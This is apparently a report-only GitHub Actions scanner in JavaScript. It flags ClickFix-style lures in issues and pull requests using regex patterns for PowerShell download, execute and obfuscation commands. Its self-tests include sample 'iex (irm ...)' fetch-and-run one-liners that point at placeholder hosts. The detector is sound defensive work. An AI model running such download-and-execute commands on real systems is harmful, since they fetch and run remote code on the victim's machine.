
'use strict';

const fs = require('node:fs');
const EVENT = process.env.GITHUB_EVENT_NAME || 'unknown';

function normalize(value) {
  return String(value || '')
    .normalize('NFKC')
    .replace(/[\u200B-\u200F\u2060\uFEFF]/g, '')
    .replace(/\u00A0/g, ' ')
    .slice(0, 100_000);
}

function classify(value) {
  const text = normalize(value);

  const download = /\b(?:irm|iwr|invoke[\s-]*restmethod|invoke[\s-]*webrequest)\b/i.test(text);

  const execute = /\b(?:iex|invoke[\s-]*expression)\b/i.test(text);

  const paste = /\b(?:open\s+(?:windows\s+)?powershell|win\s*\+\s*x|copy\s+and\s+paste|paste\s+(?:this|the following|the command)|run\s+(?:this|the following)|execute\s+(?:this|the following))\b/i.test(text);

  const obfuscation =
    /\{\s*\d+\s*\}[\s\S]{0,100}-\s*f\b|-\s*f\b[\s\S]{0,100}\{\s*\d+\s*\}/i.test(text)
    || /(?:^|\s)-enc(?:odedcommand)?\b|frombase64string/i.test(text);

  const saysDoNotRun =
    /\b(?:do\s+not|don't|dont|never|avoid)\s+(?:paste|run|execute|copy)\b/i.test(text);

  if (download && execute && paste && !saysDoNotRun) {
    return {
      level: 'HIGH CONFIDENCE',
      signals: [
        'download command',
        'execution command',
        'instruction to paste/run'
      ]
    };
  }

  if (
    (download && execute) ||
    (download && paste) ||
    (execute && paste && obfuscation) ||
    (obfuscation && (download || execute))
  ) {
    const signals = [];

    if (download) signals.push('download command');
    if (execute) signals.push('execution command');
    if (paste) signals.push('instruction to paste/run');
    if (obfuscation) signals.push('obfuscation marker');
    if (saysDoNotRun) signals.push('explicit warning not to execute');

    return { level: 'WARNING', signals };
  }

  return { level: 'NONE', signals: [] };
}

function candidates(payload) {
  switch (EVENT) {
    case 'issues':
      return [{
        source: 'issue title/body',
        text: `${payload.issue?.title || ''}\n${payload.issue?.body || ''}`
      }];

    case 'issue_comment':
      return [{
        source: 'issue/PR comment',
        text: payload.comment?.body || ''
      }];

    case 'pull_request':
      return [{
        source: 'PR title/body',
        text: `${payload.pull_request?.title || ''}\n${payload.pull_request?.body || ''}`
      }];

    case 'pull_request_review':
      return [{
        source: 'PR review',
        text: payload.review?.body || ''
      }];

    case 'pull_request_review_comment':
      return [{
        source: 'PR review comment',
        text: payload.comment?.body || ''
      }];

    default:
      return [];
  }
}

function selfTest() {
  const tests = [
    [
      'ClickFix-like message',
      'Open PowerShell and paste this: iex (irm ("{0}cache.{1}bs" -f "example", "invalid"))',
      'HIGH CONFIDENCE'
    ],
    [
      'Defensive warning',
      "Do not run this: iex (irm 'https://example.invalid/payload'). It is malicious.",
      'WARNING'
    ],
    [
      'Normal support comment',
      'The shader cache can take a while to rebuild after a graphics driver update.',
      'NONE'
    ]
  ];

  let failures = 0;

  for (const [name, sample, expected] of tests) {
    const actual = classify(sample).level;
    const ok = actual === expected;

    console.log(
      `${ok ? 'PASS' : 'FAIL'}: ${name} (expected ${expected}, got ${actual})`
    );

    if (!ok) failures++;
  }

  if (failures) process.exitCode = 1;
  else console.log('All self-tests passed.');
}

function main() {
  if (EVENT === 'workflow_dispatch') return selfTest();

  const eventPath = process.env.GITHUB_EVENT_PATH;

  if (!eventPath) {
    throw new Error('GITHUB_EVENT_PATH is missing.');
  }

  const payload = JSON.parse(fs.readFileSync(eventPath, 'utf8'));
  const items = candidates(payload);

  if (!items.length) {
    console.log(`No supported text field for event: ${EVENT}`);
    return;
  }

  const findings = items.map(item => ({
    ...item,
    result: classify(item.text)
  }));

  const flagged = findings.filter(
    item => item.result.level !== 'NONE'
  );

  console.log(`Security scan: ${EVENT}; ${items.length} item(s) scanned.`);

  const summary = [
    '## Security scanner',
    '',
    `- Event: \`${EVENT}\``,
    `- Items scanned: ${items.length}`
  ];

  if (!flagged.length) {
    console.log('No initial ClickFix pattern detected.');
    summary.push('- Result: **No initial ClickFix pattern detected**');
  } else {
    summary.push('', '### Findings');

    for (const item of flagged) {
      const message =
        `${item.result.level} in ${item.source}. Signals: ${item.result.signals.join(', ')}. Manual review required.`;

      console.log(
        `::warning title=Security scanner - ${item.result.level}::${message}`
      );

      summary.push(
        `- **${item.result.level}** in ${item.source}: ${item.result.signals.join(', ')}`
      );
    }
  }

  summary.push(
    '',
    '> Report-only mode: no comments, labels, or accounts are modified.'
  );

  if (process.env.GITHUB_STEP_SUMMARY) {
    fs.appendFileSync(
      process.env.GITHUB_STEP_SUMMARY,
      `${summary.join('\n')}\n`,
      'utf8'
    );
  }
}

try {
  main();
} catch (error) {
  console.error(`Security scanner failed: ${error.message}`);
  process.exitCode = 1;
}
